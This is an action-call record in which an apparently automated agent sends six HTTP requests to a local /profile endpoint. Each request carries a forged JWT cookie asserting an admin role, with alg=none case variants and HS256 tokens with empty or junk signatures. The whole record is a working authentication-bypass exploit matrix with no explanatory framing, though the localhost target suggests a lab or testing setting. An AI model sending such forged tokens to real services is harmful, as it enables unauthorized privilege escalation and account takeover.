# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"variant_none_lower","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/profile"},"reason":"alg=none(小写) + role=admin，访问 /profile","tool_name":"do_http_request"},{"identifier":"variant_none_title","params":{"headers":{"Cookie":"token=eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/profile"},"reason":"alg=None(首字母大写) 变体","tool_name":"do_http_request"},{"identifier":"variant_none_upper","params":{"headers":{"Cookie":"token=eyJhbGciOiJOT05FIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/profile"},"reason":"alg=NONE(全大写) 变体","tool_name":"do_http_request"},{"identifier":"variant_hs256_empty_sig","params":{"headers":{"Cookie":"token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/profile"},"reason":"alg=HS256 + 空签名变体","tool_name":"do_http_request"},{"identifier":"variant_hs256_junk_sig","params":{"headers":{"Cookie":"token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.unsigned"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/profile"},"reason":"alg=HS256 + 任意字符串签名变体","tool_name":"do_http_request"},{"identifier":"variant_none_junk_sig","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.unsigned"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/profile"},"reason":"alg=none + 任意字符串签名变体","tool_name":"do_http_request"}],"identifier":"alg_variant_matrix"}
```

